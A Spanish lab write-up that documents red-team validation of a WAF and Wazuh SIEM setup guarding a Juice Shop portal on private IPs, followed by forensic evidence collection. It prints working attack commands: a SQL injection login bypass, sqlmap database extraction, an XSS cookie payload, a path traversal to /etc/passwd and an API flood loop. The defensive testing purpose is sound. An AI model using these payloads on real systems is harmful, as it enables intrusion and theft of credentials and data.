# Fase 5: Validación Red Team, Pruebas Comparativas y Preservación Forense

[<- Anterior: Fase 4 — SIEM Wazuh e ITAM GLPI](04-observabilidad-siem-wazuh-e-itam-glpi.md) | [Volver al README principal ->](../README.md)

---

## 1. Batería de Pruebas Ofensivas desde Kali Linux (`192.168.211.129`)

Todas las pruebas se ejecutaron atravesando la interfaz externa WAN del FortiGate (`https://192.168.211.130`) para validar la defensa en profundidad real:

### 1.1. Reconocimiento y Escaneo Perimetral (`Nmap` y `Nikto`)
```bash
nmap -sV -p 22,80,443 192.168.211.130
nikto -h [https://192.168.211.130](https://192.168.211.130) -ssl -Tuning 123b -maxtime 45s
```
- **Resultado:** `Nmap` confirma puertos `22/tcp` y `80/tcp` filtrados y únicamente `443/tcp` abierto. `Nikto` verifica el certificado `CN=portal.coopistmena.pa` y las cabeceras `Strict-Transport-Security` y `Content-Security-Policy`.

### 1.2. Explotación Web OWASP Top 10 y APIs REST
```bash
# 1. Bypass SQLi en Login (Parche Virtual 100501)
curl -k -i -X POST "[https://192.168.211.130/rest/user/login](https://192.168.211.130/rest/user/login)" \
  -H "Content-Type: application/json" \
  -d '{"email":"admin@coopistmena.pa'\'' OR 1=1--","password":"test"}'

# 2. Extracción SQLi automatizada con SQLMap (Parche Virtual 100502)
sqlmap -u "[https://192.168.211.130/rest/products/search?q=apple](https://192.168.211.130/rest/products/search?q=apple)" --batch --level=2 --risk=1 --dbs

# 3. Cross-Site Scripting (XSS) y Local File Inclusion (LFI)
curl -k -I "[https://192.168.211.130/rest/products/search?q=%3Cscript%3Ealert(document.cookie)%3C/script%3E](https://192.168.211.130/rest/products/search?q=%3Cscript%3Ealert(document.cookie)%3C/script%3E)"
curl -k -I "[https://192.168.211.130/ftp?file=../../../../etc/passwd](https://192.168.211.130/ftp?file=../../../../etc/passwd)"

# 4. Abuso de API REST y Rate Limiting (HTTP 429)
seq 1 35 | xargs -P 10 -I {} curl -k -s -o /dev/null -w "%{http_code}\n" "[https://192.168.211.130/api/Products](https://192.168.211.130/api/Products)" | sort | uniq -c
```

---

## 2. Matriz Comparativa de Resultados (WAF Desactivado vs. WAF Activo)

| Vector de Ataque | Endpoint / Objetivo | WAF Desactivado (`Off`) | WAF Activo (`PARANOIA=2` + Parches) | Alerta Wazuh SIEM |
| :--- | :--- | :--- | :--- | :--- |
| **SQLi Auth Bypass** | `POST /rest/user/login` | `HTTP 200` (Token JWT emitido) | `HTTP/2 403 Forbidden` (Regla `100501`) | ID `100203` (Nivel 13 - Crítica) |
| **SQLi Unión / Dump** | `GET /rest/products/search?q=` | `HTTP 200` (Volcado tabla `Users`) | `HTTP/2 403 Forbidden` (Regla `100502`) | ID `100203` (Nivel 13 - Crítica) |
| **Cross-Site Scripting** | `GET /rest/products/search?q=<script>` | `HTTP 200` (Payload reflejado) | `HTTP/2 403 Forbidden` (OWASP CRS) | ID `100202` (Nivel 10 - Alta) |
| **Path Traversal / LFI** | `GET /ftp?file=../../../../etc/passwd` | Exposición de rutas internas | `HTTP/2 403 Forbidden` (OWASP CRS) | ID `100202` (Nivel 10 - Alta) |
| **Fuerza Bruta / Flood API** | `GET /api/Products` (35 req/ráfaga) | `35 x HTTP 200` | `26 x HTTP 200` / `9 x HTTP 429` | ID `100201` (Nivel 7 - Media) |

---

## 3. Preservación Forense Volátil (RFC 3227) y Empaquetado Offline

Para garantizar la cadena de custodia sin apagar las máquinas virtuales tras el simulacro de incidente, se recolectaron artefactos volátiles y se sellaron con **SHA-256**:

```bash
mkdir -p ~/istmo-soc/forense
date -u > ~/istmo-soc/forense/ubuntu_volatil.txt
ss -tulnp >> ~/istmo-soc/forense/ubuntu_volatil.txt
ps auxf >> ~/istmo-soc/forense/ubuntu_volatil.txt
cp ~/istmo-soc/coop-waf/logs/audit.log ~/istmo-soc/forense/waf_audit_evidencia.log
sha256sum ~/istmo-soc/forense/* | tee ~/istmo-soc/forense/hashes_ubuntu_sha256.txt
```

Adicionalmente, las imágenes Docker del WAF y del portal se empaquetaron para despliegue sin conexión a Internet:

```bash
sudo docker save -o ~/istmo-soc/offline-images/coop-waf-portal.tar owasp/modsecurity-crs:nginx bkimminich/juice-shop:latest
```

![Evidencia Validación Red Team y Wazuh](assets/05-validacion-kali-wazuh.png)
